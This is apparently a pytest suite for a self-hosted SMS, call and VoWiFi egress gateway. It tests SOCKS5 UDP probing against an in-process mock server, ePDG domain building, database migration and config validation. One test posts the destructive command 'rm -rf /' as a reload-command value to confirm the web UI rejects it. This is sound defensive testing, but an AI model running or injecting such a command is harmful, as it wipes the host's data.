            assert body["type"] == "answer"
            assert "m=audio" in body["sdp"]

            # Apply answer on client PC cleanly, then tear down server WebRTC
            async def apply_answer():
                await pc_client.setRemoteDescription(RTCSessionDescription(sdp=body["sdp"], type=body["type"]))
                await asyncio.sleep(0.15)

            auth.portal.call(apply_answer)

            st = auth.get("/api/v1/calls/status").json()
            assert st["aiortc_available"] is True
            assert st["audio"]["active"] is True

            del_res = auth.delete("/api/v1/calls/webrtc")
            assert del_res.status_code == 200
            assert del_res.json()["webrtc_state"] == "closed"
            assert auth.get("/api/v1/calls/status").json()["webrtc_state"] == "closed"
        finally:
            with __import__("contextlib").suppress(Exception):
                auth.portal.call(pc_client.close)


class TestPhase2BFrontendAndModalFix:
    def test_calls_tab_and_notification_checkbox_present(self, client):
        html = client.get("/").text
        js = client.get("/static/app.js").text
        css = client.get("/static/style.css").text
        for needle in (
            'data-tab="calls"',
            'id="call-ring-dot"',
            'id="call-incoming-banner"',
            'id="tab-calls"',
            'id="call-dialpad"',
            'id="call-remote-audio"',
            'id="call-audio-backend"',
            '<option value="call">通话</option>',
        ):
            assert needle in html, needle
        for needle in ("notify_call", "/api/v1/calls/offer", "/api/v1/calls/dtmf", "applyCallState"):
            assert needle in js, needle
        for needle in (".call-banner", ".dialpad", ".call-ring-dot"):
            assert needle in css, needle

    def test_keepalive_edit_modal_stale_cache_fix(self, client):
        js = client.get("/static/app.js").text
        assert "function drawBody(preserveCurrent = false)" in js
        assert "drawBody(false);" in js
        assert "drawBody(true);" in js
        assert "state.kaNewDraft" in js
        assert '$("#modal-body").innerHTML = "";' in js



# ===========================================================================
# ===========================================================================
# Phase 3 (v7) — dedicated single-phone VoWiFi egress gateway
#   OpenWrt PassWall SOCKS5 node pool, real RFC 1928 UDP ASSOCIATE probing,
#   auto-switch on SIM change, zero Fake-IP sing-box config, PassWall export
# ===========================================================================
import ipaddress  # noqa: E402
import socket  # noqa: E402
import struct  # noqa: E402
import threading  # noqa: E402
from pathlib import Path  # noqa: E402

from app import egress as egress_mod  # noqa: E402


# --------------------------------------------------------------- mock socks5
class MockSocks5Server:
    """In-process RFC 1928 server used to exercise the **real** prober.

    Speaks the wire protocol on ``127.0.0.1`` so ``probe_socks5_proxy`` runs
    unmodified against it: greeting + method negotiation, RFC 1929 auth, TCP
    ``UDP ASSOCIATE`` and an actual SOCKS5 UDP relay that answers the DNS query
    with a well-formed response.

    ``mode``:
      * ``ok``           — happy path (TCP + auth + UDP relay)
      * ``udp_rejected`` — ``UDP ASSOCIATE`` answered with REP=0x07
      * ``udp_silent``   — UDP relay accepted but never answers
      * ``auth_required``— the server demands username/password auth
    """

    def __init__(
        self,
        *,
        mode: str = "ok",
        username: str = "",
        password: str = "",
        require_auth: bool = False,
    ) -> None:
        self.mode = mode
        self.username = username
        self.password = password
        self.require_auth = require_auth or bool(username)
        self._srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._srv.bind(("127.0.0.1", 0))
        self._srv.listen(8)
        self.host, self.port = self._srv.getsockname()
        self._udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self._udp.bind(("127.0.0.1", 0))
        self.udp_port = self._udp.getsockname()[1]
        self._stop = threading.Event()
        self.requests: list[dict] = []
        self._threads = [
            threading.Thread(target=self._accept_loop, daemon=True),
            threading.Thread(target=self._udp_loop, daemon=True),
        ]

    # -------------------------------------------------------------- helpers
    def __enter__(self):
        for t in self._threads:
            t.start()
        return self

    def __exit__(self, *exc):
        self.close()

    def close(self):
        self._stop.set()
        for sock in (self._srv, self._udp):
            try:
                sock.close()
            except OSError:
                pass
        for t in self._threads:
            t.join(timeout=1.0)

    @staticmethod
    def _recv_exact(conn: socket.socket, size: int) -> bytes:
        buf = b""
        while len(buf) < size:
            chunk = conn.recv(size - len(buf))
            if not chunk:
                raise ConnectionError("client closed")
            buf += chunk
        return buf

    def _accept_loop(self):
        while not self._stop.is_set():
            try:
                conn, _ = self._srv.accept()
            except OSError:
                return
            threading.Thread(target=self._handle, args=(conn,), daemon=True).start()

    def _handle(self, conn: socket.socket):
        try:
            conn.settimeout(5)
            ver, nmethods = self._recv_exact(conn, 2)
            methods = self._recv_exact(conn, nmethods)
            self.requests.append({"stage": "greeting", "version": ver, "methods": list(methods)})
            if self.require_auth:
                if 0x02 not in methods:
                    conn.sendall(b"\x05\xff")
                    return
                conn.sendall(b"\x05\x02")
                sub = self._recv_exact(conn, 2)  # \x01 ULEN
                user = self._recv_exact(conn, sub[1]).decode()
                plen = self._recv_exact(conn, 1)[0]
                pwd = self._recv_exact(conn, plen).decode()
                self.requests.append({"stage": "auth", "username": user})
                if user != self.username or pwd != self.password:
                    conn.sendall(b"\x01\x01")
                    return
                conn.sendall(b"\x01\x00")
            else:
                conn.sendall(b"\x05\x00")
            hdr = self._recv_exact(conn, 4)  # VER CMD RSV ATYP
            if hdr[3] == 0x01:
                addr = self._recv_exact(conn, 4)
            elif hdr[3] == 0x04:
                addr = self._recv_exact(conn, 16)
            else:
                alen = self._recv_exact(conn, 1)[0]
                addr = self._recv_exact(conn, alen)
            port = struct.unpack(">H", self._recv_exact(conn, 2))[0]
            self.requests.append(
                {"stage": "command", "cmd": hdr[1], "atyp": hdr[3], "addr": addr, "port": port}
            )
            if hdr[1] != 0x03:  # only UDP ASSOCIATE is supported by this mock
                conn.sendall(b"\x05\x07\x00\x01" + b"\x00" * 4 + b"\x00\x00")
                return
            if self.mode == "udp_rejected":
                conn.sendall(b"\x05\x07\x00\x01" + b"\x00" * 4 + b"\x00\x00")
                return
            # RFC 1928: BND.ADDR 0.0.0.0 means "the relay lives on my host"
            conn.sendall(b"\x05\x00\x00\x01" + b"\x00" * 4 + struct.pack(">H", self.udp_port))
            while not self._stop.is_set():
                if not conn.recv(1024):
                    break
        except (OSError, ConnectionError):
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _udp_loop(self):
        while not self._stop.is_set():
            try:
                data, peer = self._udp.recvfrom(4096)
            except OSError:
                return
            self.requests.append({"stage": "udp", "bytes": len(data)})
            if self.mode == "udp_silent" or len(data) < 12:
                continue
            # RSV(2) FRAG(1) ATYP(1) ADDR PORT then the DNS payload
            atyp = data[3]
            off = 4 + (4 if atyp == 0x01 else 16 if atyp == 0x04 else 1 + data[4]) + 2
            query = data[off:]
            if len(query) < 12:
                continue
            # echo the DNS id, set QR=1 + RA, keep the question, add one A record
            reply = query[:2] + b"\x81\x80" + query[4:6] + b"\x00\x01\x00\x00\x00\x00"
            reply += query[12:]
            reply += b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 60, 4) + bytes([1, 1, 1, 1])
            self._udp.sendto(
                b"\x00\x00\x00\x01" + bytes([1, 1, 1, 1]) + struct.pack(">H", 53) + reply, peer
            )


@pytest.fixture()
def socks5_server():
    """Factory: build a running :class:`MockSocks5Server` (auto-closed)."""
    servers: list[MockSocks5Server] = []

    def make(**kw):
        server = MockSocks5Server(**kw).__enter__()
        servers.append(server)
        return server

    yield make
    for server in servers:
        server.close()


@pytest.fixture()
def egress_client(app_factory):
    """Authenticated client for the egress gateway (no real network access).

    The probe hooks are stubs: ``egress_socks_prober`` records calls and returns
    a healthy TCP+UDP result so CRUD/config tests never touch a socket. The
    real RFC 1928 prober is covered separately by ``TestSocks5Prober``.
    """
    calls: list[dict] = []

    async def prober(host, port, *, username="", password=""):
        calls.append({"host": host, "port": port, "username": username, "password": password})
        return {
            "ok": True,
            "tcp_ok": True,
            "auth_ok": True,
            "udp_ok": True,
            "dns_ok": True,
            "relay": f"{host}:{port + 10000}",
            "ms": 42,
            "error": None,
            "stage": None,
            "detail": "TCP 握手正常 · SOCKS5 UDP 转发正常 (1.1.1.1:53 响应, 42ms)",
        }

    app = app_factory(egress_socks_prober=prober)
    with TestClient(app) as c:
        assert c.post("/api/v1/auth/login", json={"password": ADMIN_PW}).status_code == 200
        c.probe_calls = calls
        c.egress_app = app
        yield c


def _save_gateway(client, **overrides) -> dict:
    """Enable the gateway with the documented defaults plus ``overrides``."""
    body = {"enabled": True}
    body.update(overrides)
    res = client.post("/api/v1/egress/config", json=body)
    assert res.status_code == 200, res.text
    return res.json()


def _add_proxy(client, name="香港 HK", host="192.168.1.10", port=1081, **kw) -> dict:
    body = {"name": name, "host": host, "port": port}
    body.update(kw)
    res = client.post("/api/v1/egress/proxies", json=body)
    assert res.status_code == 200, res.text
    return res.json()["proxy"]


def _add_rule(client, mcc, mnc, proxy_id, **kw) -> dict:
    body = {"mcc": mcc, "mnc": mnc, "proxy_id": proxy_id}
    body.update(kw)
    res = client.post("/api/v1/egress/rules", json=body)
    assert res.status_code == 200, res.text
    return res.json()["rule"]


def _written_config(client) -> dict:
    """Parse the ``sing-box.json`` the server actually wrote to DATA_DIR."""
    path = client.app.state.egress.output_path()
    assert path.exists(), f"{path} was not written"
    return json.loads(path.read_text(encoding="utf-8"))


class TestEpdgDomainBuilder:
    """3GPP TS 23.003 ePDG FQDN — the zero-stripping bug is the #1 failure mode."""

    def test_lucky_hk_mnc00_is_mnc000(self):
        from app.egress import epdg_domain_for

        # 454 / 00 MUST be mnc000 — "mnc00" would be a different (broken) name.
        assert epdg_domain_for("454", "00") == "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org"
        assert "mnc00.mcc" not in epdg_domain_for("454", "00")
        assert "mnc0.mcc" not in epdg_domain_for("454", "00")

    def test_3uk_mnc20_is_mnc020(self):
        from app.egress import epdg_domain_for

        assert epdg_domain_for("234", "20") == "epdg.epc.mnc020.mcc234.pub.3gppnetwork.org"

    def test_tmobile_mnc240_stays_mnc240(self):
        from app.egress import epdg_domain_for

        assert epdg_domain_for("310", "240") == "epdg.epc.mnc240.mcc310.pub.3gppnetwork.org"
        assert epdg_domain_for("310", "260") == "epdg.epc.mnc260.mcc310.pub.3gppnetwork.org"

    def test_single_digit_mnc_is_zero_padded(self):
        from app.egress import epdg_domain_for

        assert epdg_domain_for("454", "6") == "epdg.epc.mnc006.mcc454.pub.3gppnetwork.org"
        assert epdg_domain_for("234", "9") == "epdg.epc.mnc009.mcc234.pub.3gppnetwork.org"

    def test_custom_override_wins_and_is_lowercased(self):
        from app.egress import epdg_domain_for

        assert epdg_domain_for("454", "00", " EPDG.CUSTOM.Example.COM ") == "epdg.custom.example.com"
        assert epdg_domain_for("454", "00", "   ") == "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org"
        assert epdg_domain_for("454", "00", "") == "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org"

    def test_invalid_plmn_is_rejected_not_guessed(self):
        import pytest as _pytest

        from app.egress import epdg_domain_for

        for mcc, mnc in (("45", "00"), ("4544", "00"), ("abc", "00"), ("454", ""), ("454", "2400"), ("454", "2a")):
            with _pytest.raises(ValueError):
                epdg_domain_for(mcc, mnc)

    def test_hint_table_presets(self):
        from app.egress import epdg_domain_for, presets

        table = {p["plmn"]: p for p in presets()}
        for plmn in ("454-00", "310-240", "310-260", "454-03", "454-06", "454-12",
                     "234-20", "234-10", "234-30", "234-33", "515-66", "440-10", "440-20"):
            assert plmn in table, plmn
            preset = table[plmn]
            assert preset["epdg_domain"] == epdg_domain_for(preset["mcc"], preset["mnc"])
        assert table["454-00"]["epdg_domain"] == "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org"
        assert table["234-20"]["epdg_domain"] == "epdg.epc.mnc020.mcc234.pub.3gppnetwork.org"
        assert "UK" in table["234-20"]["region"] or "英国" in table["234-20"]["label"]

    def test_fake_ip_range_detection(self):
        from app.egress import is_fake_ip

        assert is_fake_ip("198.18.0.5") is True
        assert is_fake_ip("198.19.255.254") is True
        assert is_fake_ip("198.17.255.255") is False
        assert is_fake_ip("198.20.0.1") is False
        assert is_fake_ip("203.0.113.10") is False
        assert is_fake_ip("not-an-ip") is False

    def test_ike_probe_packet_is_a_28_byte_ike_sa_init(self):
        from app.egress import build_ike_sa_init

        pkt = build_ike_sa_init(0x1122334455667788)
        assert len(pkt) == 28
        assert pkt[:8] == bytes.fromhex("1122334455667788")  # initiator SPI
        assert pkt[8:16] == b"\x00" * 8                      # responder SPI
        assert pkt[16] == 0                                  # no next payload
        assert pkt[17] == 0x20                               # IKEv2
        assert pkt[18] == 0x08                               # initiator flag
        assert pkt[19] == 34                                 # IKE_SA_INIT
        assert int.from_bytes(pkt[24:28], "big") == 28       # total length

    def test_socks5_host_validation(self):
        from app.egress import validate_socks_host

        assert validate_socks_host(" 192.168.1.10 ") == "192.168.1.10"
        assert validate_socks_host("passwall.lan") == "passwall.lan"
        assert validate_socks_host("fd00::1") == "fd00::1"
        import pytest as _pytest

        for bad in ("", "  ", "http://192.168.1.1", "192.168.1.1:1081", "a b"):
            with _pytest.raises(ValueError):
                validate_socks_host(bad)

    def test_bypass_list_sanitisers(self):
        from app.egress import by_cidr, by_domain

        assert by_domain([" Example.COM ", ".foo.bar", "http://bad/x", ""]) == ["example.com", "foo.bar"]
        assert by_cidr(["10.0.0.0/8", "1.2.3.4", "nonsense", "10.0.0.0/8"]) == ["10.0.0.0/8", "1.2.3.4"]


class TestSchemaV7Migration:
    """v5/v6 → v7: ``socks_proxies`` table + lossless ``egress_rules.proxy_id``."""

    @staticmethod
    def _v6_dump() -> str:
        return """
        CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);
        CREATE TABLE sms_messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT, direction TEXT NOT NULL,
            slot_index INTEGER, sub_id INTEGER, address TEXT NOT NULL, body TEXT NOT NULL,
            ts INTEGER NOT NULL, received_at INTEGER, system_sms_id INTEGER,
            read INTEGER NOT NULL DEFAULT 0, source TEXT NOT NULL DEFAULT 'agent',
            profile_iccid TEXT, fingerprint TEXT, created_at INTEGER NOT NULL,
            UNIQUE (direction, slot_index, system_sms_id, address, ts),
            UNIQUE (direction, slot_index, address, body, ts)
        );
        CREATE TABLE call_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT, direction TEXT NOT NULL, number TEXT NOT NULL DEFAULT '',
            slot_index INTEGER, sub_id INTEGER, status TEXT NOT NULL DEFAULT 'ringing',
            started_at INTEGER NOT NULL, answered_at INTEGER, ended_at INTEGER,
            duration_sec INTEGER NOT NULL DEFAULT 0, created_at INTEGER NOT NULL
        );
        CREATE TABLE audit_events (
            id INTEGER PRIMARY KEY AUTOINCREMENT, ts INTEGER NOT NULL, category TEXT NOT NULL,
            action TEXT NOT NULL, status TEXT NOT NULL DEFAULT 'ok', slot_index INTEGER,
            se_index INTEGER, iccid TEXT, message TEXT, detail TEXT,
            actor TEXT NOT NULL DEFAULT 'webui', related_id INTEGER
        );
        CREATE TABLE egress_rules (
            id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL,
            enabled INTEGER NOT NULL DEFAULT 1, mcc TEXT NOT NULL, mnc TEXT NOT NULL,
            iccid TEXT, epdg_override TEXT, proxy_group TEXT NOT NULL DEFAULT '',
            selected_node TEXT NOT NULL DEFAULT '', fail_closed INTEGER NOT NULL DEFAULT 1,
            auto_switch INTEGER NOT NULL DEFAULT 1, last_probe_at INTEGER,
            last_probe_ok INTEGER, last_probe_ms INTEGER, last_probe_detail TEXT,
            created_at INTEGER NOT NULL, updated_at INTEGER NOT NULL
        );
        INSERT INTO meta VALUES ('schema_version', '6');
        INSERT INTO meta VALUES ('egress_config', '{"enabled": true, "router_type": "mihomo",
            "controller_url": "http://192.168.1.10:9090", "default_proxy_group": "VoWiFi HK",
            "auto_sync_on_sim_change": true, "probe_interval_secs": 120}');
        INSERT INTO egress_rules(name, enabled, mcc, mnc, iccid, epdg_override, proxy_group,
                                 selected_node, fail_closed, auto_switch, last_probe_at,
                                 last_probe_ok, last_probe_ms, last_probe_detail, created_at, updated_at)
            VALUES ('Lucky HK', 1, '454', '00', '8985201234567890123', NULL, 'VoWiFi HK',
                    'HK-Lucky-01', 1, 1, 1700000000000, 1, 85, '{"ok": true}',
                    1700000000000, 1700000000001);
        INSERT INTO egress_rules(name, enabled, mcc, mnc, proxy_group, selected_node, fail_closed,
                                 auto_switch, created_at, updated_at)
            VALUES ('3UK', 0, '234', '20', 'VoWiFi UK', 'UK-3UK-01', 0, 0, 1700000000002, 1700000000003);
        INSERT INTO sms_messages(direction, slot_index, sub_id, address, body, ts, created_at)
            VALUES ('in', 0, 2, '+15550001', 'hello v6', 1700000000000, 1);
        """

    def test_v6_database_upgrades_to_v7_losslessly(self, tmp_path):
        import sqlite3

        from app.db import DEFAULT_EGRESS_CONFIG, SCHEMA_VERSION, Database

        v6_path = tmp_path / "v6.db"
        conn = sqlite3.connect(str(v6_path))
        conn.executescript(self._v6_dump())
        conn.commit()
        conn.close()

        db = Database(v6_path)
        db.connect()
        try:
            assert SCHEMA_VERSION == 7
            assert db.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
            assert db.migration_notes["previous_version"] == 6
            assert db.migration_notes["socks_proxies_created"] is True
            assert db.migration_notes["egress_v7_added"] == ["proxy_id"]
            assert db.scalar("PRAGMA integrity_check") == "ok"

            # ---- new table ------------------------------------------------
            cols = {r["name"] for r in db.query("PRAGMA table_info(socks_proxies)")}
            assert {
                "id", "name", "region", "host", "port", "username", "password", "enabled",
                "last_probe_at", "last_probe_ok", "last_udp_ok", "last_probe_ms",
                "last_probe_detail", "created_at", "updated_at",
            } == cols

            # ---- egress_rules keeps every v6 column + value ----------------
            rule_cols = {r["name"] for r in db.query("PRAGMA table_info(egress_rules)")}
            assert {"proxy_id", "proxy_group", "selected_node", "last_probe_detail"} <= rule_cols
            rows = db.query("SELECT * FROM egress_rules ORDER BY id")
            assert len(rows) == 2
            lucky, uk = rows
            assert lucky["name"] == "Lucky HK"
            assert (lucky["mcc"], lucky["mnc"]) == ("454", "00")
            assert lucky["iccid"] == "8985201234567890123"
            assert lucky["proxy_group"] == "VoWiFi HK" and lucky["selected_node"] == "HK-Lucky-01"
            assert lucky["fail_closed"] == 1 and lucky["auto_switch"] == 1
            assert lucky["last_probe_ok"] == 1 and lucky["last_probe_ms"] == 85
            assert lucky["last_probe_detail"] == '{"ok": true}'
            assert lucky["proxy_id"] is None            # new column starts empty
            assert uk["enabled"] == 0 and uk["fail_closed"] == 0 and uk["auto_switch"] == 0

            # ---- config migrates to the v7 shape ---------------------------
            cfg = db.get_egress_config()
            # legacy v6 Clash keys (router_type/controller_url/secret/…) are
            # dropped; every v7 key takes its documented default
            assert cfg == {**DEFAULT_EGRESS_CONFIG, "enabled": True}
            assert cfg["mode"] == "auto" and cfg["inbound_mode"] == "tproxy"
            assert cfg["bypass_china"] is True and cfg["custom_bypass_domains"] == []

            # ---- unrelated data survived -----------------------------------
            assert db.scalar("SELECT COUNT(*) FROM sms_messages") == 1
        finally:
            db.close()

        # reconnecting is idempotent
        db2 = Database(v6_path)
        db2.connect()
        try:
            assert db2.migration_notes["socks_proxies_created"] is False
            assert db2.migration_notes["egress_v7_added"] == []
            assert db2.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
            assert len(db2.query("SELECT * FROM egress_rules")) == 2
        finally:
            db2.close()

    def test_config_coercion_keeps_lists_and_nulls(self, tmp_path):
        from app.db import Database

        db = Database(tmp_path / "cfg.db")
        db.connect()
        try:
            saved = db.set_egress_config({
                "custom_bypass_domains": "a.com\n\nb.com\na.com\n",
                "custom_bypass_cidrs": ["10.0.0.0/8"],
                "manual_proxy_id": "7",
                "tproxy_port": 99999,
                "mode": "nonsense",
                "default_action": "nonsense",
            })
            assert saved["custom_bypass_domains"] == ["a.com", "b.com"]
            assert saved["custom_bypass_cidrs"] == ["10.0.0.0/8"]
            assert saved["manual_proxy_id"] == 7
            assert saved["tproxy_port"] == 65535           # clamped, never crashes
            assert saved["mode"] == "auto" and saved["default_action"] == "direct"
            assert db.get_egress_config() == saved
            cleared = db.set_egress_config({**saved, "manual_proxy_id": None})
            assert cleared["manual_proxy_id"] is None
        finally:
            db.close()

    def test_live_database_temp_copy_migrates_without_touching_data(self, tmp_path):
        """Migrate an isolated *copy* of ``data/gateway.db`` — never the live DB."""
        import hashlib
        import sqlite3
        from pathlib import Path

        from app.db import Database

        live_db = Path(__file__).resolve().parent.parent / "data" / "gateway.db"
        if not live_db.exists():
            pytest.skip("no live database in this checkout")
        before = hashlib.sha256(live_db.read_bytes()).hexdigest()
        rows_before = {}
        temp_copy = tmp_path / "live_copy_v7.db"
        src = sqlite3.connect(f"file:{live_db}?mode=ro", uri=True)
        dst = sqlite3.connect(str(temp_copy))
        try:
            src.backup(dst)  # a consistent copy incl. the WAL — the live file is only read
            for table in ("sms_messages", "call_logs", "keepalive_tasks", "audit_events", "egress_rules"):
                rows_before[table] = src.execute(f"SELECT COUNT(*) FROM {table}").fetchone()[0]
        finally:
            dst.close()
            src.close()

        migrated = Database(temp_copy)
        migrated.connect()
        try:
            assert migrated.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
            assert migrated.scalar("PRAGMA integrity_check") == "ok"
            assert migrated.query_one(
                "SELECT name FROM sqlite_master WHERE type='table' AND name='socks_proxies'"
            )
            rule_cols = {r["name"] for r in migrated.query("PRAGMA table_info(egress_rules)")}
            assert "proxy_id" in rule_cols
            for table, count in rows_before.items():
                assert migrated.scalar(f"SELECT COUNT(*) FROM {table}") == count, table
            assert migrated.get_egress_config()["mode"] == "auto"
        finally:
            migrated.close()

        # the live file is byte-for-byte untouched
        assert hashlib.sha256(live_db.read_bytes()).hexdigest() == before


class TestSocks5Prober:
    """Real RFC 1928 bytes on localhost — TCP handshake + UDP ASSOCIATE."""

    def test_happy_path_measures_tcp_and_udp(self, socks5_server):
        import asyncio

        server = socks5_server()
        result = asyncio.run(egress_mod.probe_socks5_proxy("127.0.0.1", server.port))
        assert result["ok"] is True
        assert result["tcp_ok"] is True and result["udp_ok"] is True
        assert result["dns_ok"] is True
        # the relay advertised 0.0.0.0 → the proxy host is substituted
        assert result["relay"].startswith("127.0.0.1:")
        assert result["ms"] is not None and result["ms"] >= 0
        assert "SOCKS5 UDP 转发正常" in result["detail"]
        stages = [r["stage"] for r in server.requests]
        assert stages[:3] == ["greeting", "command", "udp"]
        assert server.requests[0]["version"] == 5
        assert server.requests[0]["methods"] == [0x00]       # no auth offered
        assert server.requests[1]["cmd"] == 0x03             # UDP ASSOCIATE
        assert server.requests[1]["atyp"] == 0x01            # 0.0.0.0

    def test_udp_rejected_reports_passwall_hint(self, socks5_server):
        import asyncio

        server = socks5_server(mode="udp_rejected")
        result = asyncio.run(egress_mod.probe_socks5_proxy("127.0.0.1", server.port))
        assert result["ok"] is False
        assert result["tcp_ok"] is True and result["udp_ok"] is False
        assert result["stage"] == "udp_associate"
        assert "UDP ASSOCIATE 失败" in result["detail"]
        assert "PassWall" in result["detail"] and "UDP" in result["detail"]

    def test_udp_silent_times_out(self, socks5_server):
        import asyncio

        server = socks5_server(mode="udp_silent")
        result = asyncio.run(
            egress_mod.probe_socks5_proxy("127.0.0.1", server.port, udp_timeout=0.4)
        )
        assert result["ok"] is False and result["tcp_ok"] is True
        assert result["stage"] == "udp"
        assert "无回应" in result["error"]

    def test_username_password_auth_success(self, socks5_server):
        import asyncio

        server = socks5_server(username="passwall", password="s3cret")
        result = asyncio.run(
            egress_mod.probe_socks5_proxy(
                "127.0.0.1", server.port, username="passwall", password="s3cret"
            )
        )
        assert result["ok"] is True and result["auth_ok"] is True
        assert server.requests[0]["methods"] == [0x00, 0x02]   # offers RFC 1929
        assert server.requests[1]["stage"] == "auth"
        assert server.requests[1]["username"] == "passwall"

    def test_wrong_password_is_reported_as_auth_failure(self, socks5_server):
        import asyncio

        server = socks5_server(username="passwall", password="s3cret")
        result = asyncio.run(
            egress_mod.probe_socks5_proxy(
                "127.0.0.1", server.port, username="passwall", password="nope"
            )
        )
        assert result["ok"] is False and result["tcp_ok"] is True
        assert result["auth_ok"] is False
        assert result["stage"] == "auth"
        assert "账号或密码" in result["error"]

    def test_missing_credentials_vs_auth_required(self, socks5_server):
        import asyncio

        server = socks5_server(require_auth=True, username="u", password="p")
        result = asyncio.run(egress_mod.probe_socks5_proxy("127.0.0.1", server.port))
        assert result["ok"] is False and result["tcp_ok"] is True
        assert result["stage"] == "method"
        assert "账号密码" in result["error"]

    def test_connection_refused_never_raises(self):
        import asyncio

        probe = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
        probe.close()
        result = asyncio.run(egress_mod.probe_socks5_proxy("127.0.0.1", port, timeout=0.5))
        assert result["ok"] is False and result["tcp_ok"] is False
        assert result["stage"] == "connect"

    def test_wire_helpers(self):
        from app.egress import (
            build_dns_query,
            build_socks5_udp_packet,
            is_dns_response,
            parse_socks5_udp_reply,
        )

        query = build_dns_query("cloudflare.com")
        assert (query[2] >> 7) & 0x01 == 0               # QR=0 → it is a query
        assert query[2] & 0x01 == 1                      # RD flag set
        assert struct.unpack(">H", query[4:6])[0] == 1  # one question
        packet = build_socks5_udp_packet(query, "1.1.1.1", 53)
        assert packet[:4] == b"\x00\x00\x00\x01"         # RSV RSV FRAG ATYP=IPv4
        assert packet[4:8] == bytes([1, 1, 1, 1])
        assert packet[8:10] == b"\x00\x35"               # port 53
        reply = b"\x00\x00\x00\x01" + bytes([1, 1, 1, 1]) + b"\x00\x35" + b"\x00\x01\x81\x80\x00\x01"
        assert parse_socks5_udp_reply(reply) == b"\x00\x01\x81\x80\x00\x01"
        # a real DNS reply: id=0, QR=1, one question
        answer = query[:2] + b"\x81\x80" + query[4:]
        assert is_dns_response(answer) is True
        assert parse_socks5_udp_reply(reply[:10] + answer) == answer
        assert is_dns_response(query) is False         # our own query is not a reply


class TestEgressConfigApi:
    def test_status_defaults_before_configuration(self, auth):
        body = auth.get("/api/v1/egress/status").json()
        assert body["ok"] is True and body["phase"] == 3 and body["status"] == "ready"
        assert body["configured"] is False and body["enabled"] is False
        assert body["config"] == {
            "enabled": False,
            "mode": "auto",
            "manual_proxy_id": None,
            "default_action": "direct",
            "bypass_china": True,
            "bypass_google": True,
            "bypass_xiaomi_apple": True,
            "custom_bypass_domains": [],
            "custom_bypass_cidrs": [],
            "lan_dns": "192.168.1.10",
            "remote_dns": "1.1.1.1",
            "tun_address": "172.19.0.1/30",
            "tproxy_port": 7895,
            "dns_listen_port": 53,
            "inbound_mode": "tproxy",
            "config_output_path": "",
            "reload_command": "",
        }
        assert body["proxies"] == [] and body["rules"] == [] and body["active_matches"] == []
        assert body["active_target"]["outbound"] == "direct"
        assert body["active_label"] == "全部直连"
        assert any(p["plmn"] == "454-00" for p in body["presets"])
        assert any(p["plmn"] == "310-240" for p in body["presets"])
        assert set(body["modes"]) == {"auto", "manual", "direct", "block"}
        assert set(body["inbound_modes"]) == {"tproxy", "tun"}
        # the bypass table is exposed so the UI never duplicates the lists
        assert "qq.com" in body["bypass"]["china"]
        assert "googleapis.com" in body["bypass"]["google"]
        assert "miui.com" in body["bypass"]["xiaomi_apple"]

    def test_config_saves_and_regenerates(self, auth):
        body = _save_gateway(auth, bypass_china=False, custom_bypass_domains=["corp.lan"])
        cfg = body["config"]
        assert cfg["enabled"] is True and cfg["bypass_china"] is False
        assert cfg["custom_bypass_domains"] == ["corp.lan"]
        assert body["applied"] is not None and body["applied"]["path"].endswith("sing-box.json")

    def test_textarea_string_lists_are_accepted(self, auth):
        res = auth.post("/api/v1/egress/config", json={
            "custom_bypass_domains": "a.com\nb.com\n\nhttp://bad\n",
            "custom_bypass_cidrs": "10.0.0.0/8\n192.168.0.0/16\nnope\n",
        })
        assert res.status_code == 200, res.text
        cfg = res.json()["config"]
        assert cfg["custom_bypass_domains"] == ["a.com", "b.com"]
        assert cfg["custom_bypass_cidrs"] == ["10.0.0.0/8", "192.168.0.0/16"]

    def test_bad_modes_and_ports_rejected(self, auth):
        assert auth.post("/api/v1/egress/config", json={"mode": "teleport"}).status_code == 422
        assert auth.post("/api/v1/egress/config", json={"inbound_mode": "socks"}).status_code == 422
        assert auth.post("/api/v1/egress/config", json={"default_action": "proxy"}).status_code == 422
        assert auth.post("/api/v1/egress/config", json={"tproxy_port": 0}).status_code == 422
        assert auth.post("/api/v1/egress/config", json={"dns_listen_port": 70000}).status_code == 422
        assert auth.post("/api/v1/egress/config", json={"lan_dns": "1.1.1.1/32"}).status_code == 422

    def test_reload_command_can_never_be_injected_from_the_webui(self, auth, monkeypatch):
        monkeypatch.delenv("GATEWAY_EGRESS_RELOAD_CMD", raising=False)
        res = auth.post("/api/v1/egress/config", json={"reload_command": "rm -rf /"})
        assert res.status_code == 200
        assert res.json()["config"]["reload_command"] == ""
        assert auth.app.state.db.get_egress_config()["reload_command"] == ""

    def test_manual_proxy_id_must_exist(self, auth):
        res = auth.post("/api/v1/egress/config", json={"mode": "manual", "manual_proxy_id": 99})
        assert res.status_code == 200
        # unknown ids are dropped rather than producing a dangling pin
        assert res.json()["config"]["manual_proxy_id"] is None

    def test_config_requires_auth(self, client):
        assert client.get("/api/v1/egress/status").status_code == 401
        assert client.post("/api/v1/egress/config", json={}).status_code == 401
        assert client.get("/api/v1/egress/proxies").status_code == 401


class TestSocks5PoolCrud:
    def test_create_list_and_password_masking(self, auth):
        proxy = _add_proxy(auth, password="passwall-secret", username="proxyuser", region="HK")
        assert proxy["id"] >= 1
        assert proxy["address"] == "192.168.1.10:1081"
        assert proxy["password"] == "••••••••"
        assert proxy["password_set"] is True
        assert proxy["enabled"] is True and proxy["last_probe_ok"] is None
        # the stored row keeps the *real* password for the sidecar
        raw = auth.app.state.egress.get_proxy_row(proxy["id"])
        assert raw["password"] == "passwall-secret"
        listing = auth.get("/api/v1/egress/proxies").json()["proxies"]
